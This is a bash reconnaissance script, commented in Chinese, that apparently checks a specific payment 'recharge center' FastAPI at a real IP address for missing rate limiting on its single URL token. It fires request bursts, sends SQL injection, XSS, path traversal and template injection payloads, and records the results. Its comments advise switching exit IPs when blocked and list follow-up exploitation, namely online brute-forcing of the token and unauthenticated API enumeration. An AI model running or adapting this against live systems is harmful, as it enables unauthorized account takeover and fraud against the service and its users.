#!/usr/bin/env bash
# ============================================================================
# 充值中心核心 API 无速率限制/无封禁/无延迟惩罚验证 —— t 令牌可无限暴力探测
# 样例目标: https://192.252.182.25   组件: FastAPI + Pydantic（422 {"type":"decimal_parsing"}）
# 入口: GET  /api/profile?t=<token>
#       POST /api/recharge/create?t=<token>   Content-Type: application/json  body {"amount":"1"}
# 鉴权模型: 唯一鉴权因子 = URL 参数 t（机器人下发的专属链接令牌）
#   无效 t 恒返回 401 + 73B 固定体: {"detail":"访问链接无效或已过期，请从机器人重新获取"}
# 实测基线(2026-11-04 08:45-08:52 UTC, 本机 macOS bash + curl 8.x):
#   100 发请求零 429/403/503、零 Retry-After/X-RateLimit 头、零验证码、零连接重置
#   处理时延稳定 0.642-0.662s (sd<=0.051s)；SLEEP(5)/WAITFOR/pg_sleep 载荷仍 0.60-0.69s → 无延迟惩罚
# 原始证据: data/tasks/21/i3182（phaseA.csv / phaseB.csv / phaseC.csv / burstA.txt / body 与 hdr 文件）
# 复用面: 任何"鉴权只靠单一 URL 因子 t"的接口族，都可按本脚本三阶段判定限流缺失
# ============================================================================

BASE="https://192.252.182.25"   # 换目标只改这一行
# 前置条件: ① 无需任何凭据（无效 t 即可）② 443 可达 ③ -k 跳自签、--noproxy '*' 防代理改写
c() { curl -sk --noproxy '*' -o /dev/null -w '%{http_code},%{size_download},%{time_total}\n' "$@"; }

# ---------- 基线响应头检查 ----------
# 正常基线仅 server/date/content-type/content-length；grep 命中任意限流/风控头即停
curl -skI --noproxy '*' "$BASE/api/profile?t=hdr_probe" | grep -iE 'rate|limit|retry-after|throttle|captcha' \
  || echo "NONE_FOUND"

# ---------- Phase A: 50 发 @100ms（两入口各 25），验证无显式限流 ----------
# 判据: 全 401/73B；0 个 429/403/503；time_total 均值 ~0.65s 且不随序号上升
for i in $(seq 1 25); do
  c "$BASE/api/profile?t=rlA1_bad_$i" >> phaseA.csv
  c -X POST -H 'Content-Type: application/json' -d '{"amount":"1"}' \
    "$BASE/api/recharge/create?t=rlA${i}_bad" >> phaseA.csv
  sleep 0.1
done
# 实测: awk 统计 "401,GET_profile 25 / 401,POST_recharge 25"，size 全 73
# GET mean=0.662s sd=0.051s / POST mean=0.642s sd=0.037s → 无随时间上升的延迟惩罚曲线

# ---------- Phase B: SQLi/XSS/穿越/SSTI 载荷，验证无 WAF 拦截、无时间侧信道 ----------
# 判据: 全 401(73B) 或 422（Pydantic decimal_parsing 校验错误，不是拦截）；
#       SLEEP(5)/WAITFOR/pg_sleep 载荷 time_total 仍 0.60-0.69s（无 5s 延迟注入）
# 实测: GET 全 401/73B 无回显；POST 同载荷 9×422 {"type":"decimal_parsing"} + 1×401
payloads=(
  "' OR '1'='1"
  "' AND SLEEP(5)--"
  "' AND WAITFOR DELAY '0:0:5'--"
  "'; pg_sleep(5);--"
  "<script>alert(1)</script>"
  "../../../../etc/passwd"
  "{{7*7}}"
)
for p in "${payloads[@]}"; do
  c -G --data-urlencode "t=$p" "$BASE/api/profile" >> phaseB.csv
done

# ---------- Phase C-1: 冷却 60s 后复测，验证无时间窗临时封禁 ----------
sleep 60
for i in 1 2 3 4 5; do
  c "$BASE/api/profile?t=rc_bad_$i" >> phaseC.csv
  c -X POST -H 'Content-Type: application/json' -d '{"amount":"1"}' \
    "$BASE/api/recharge/create?t=rc_bad_$i" >> phaseC.csv
done
# 实测: 8×401 + 2 次 curl exit=35（瞬时 TLS 连接错误）；立即复测 3 发全 401
# 判读: 复测立即恢复 = 链路抖动（非封禁）；集中出现且复测仍失败 = IP 已被封 → 换出口或停

# ---------- Phase C-2: 单连接 keep-alive 无间隔突发 10 发 ----------
urls=(); for i in $(seq 1 10); do urls+=("$BASE/api/profile?t=burst$i"); done
c "${urls[@]}" >> burstA.txt
# 实测: 10/10 401，首包含 TLS 握手 3.02s，后续 ttfb 0.41-0.47s → 突发同样放行，可稳定持续探测

# ============================================================================
# 判据汇总（全部成立才判"无限流"）:
#   1) 50 发 @100ms 全 401/73B，零 429/403/503、零 Retry-After/X-RateLimit
#   2) 时延均值稳定不随序号上升（无延迟惩罚）
#   3) 恶意载荷不触发拦截（422=Pydantic 校验非 WAF），SLEEP 类无延迟注入
#   4) 冷却 60s 复测无封禁（区分链路抖动与封禁）
#   5) keep-alive 无间隔突发照常放行
# 常见失败原因（出现即说明目标有防护，停止硬测）:
#   - 429/403/503 或 Retry-After / X-RateLimit-* 头 → 有显式限流，降速或放弃
#   - time_total 随请求序号线性上升 → 延迟惩罚型防护
#   - 集中 exit=35/56 且复测不恢复 → IP 被封/连接重置，换出口 IP 或停
#   - 返回验证码 HTML / Set-Cookie 封禁会话 / 401 body 长度不再恒 73B → 触发风控，重新基线
# 后续利用方向:
#   - 鉴权唯一因子 = t 令牌 → 按 t 的熵（长度/字符集/生成规律在机器人侧）评估在线爆破可行性
#   - 401 恒 73B 无侧信道 → 响应无法区分"不存在/已过期"，有效性只能靠撞中非 401 确认
#   - 接口全清单可用同靶 /openapi.json 未授权枚举（见 fastapi-recharge-center-openapi-docs-unauth-api-surface）
# ============================================================================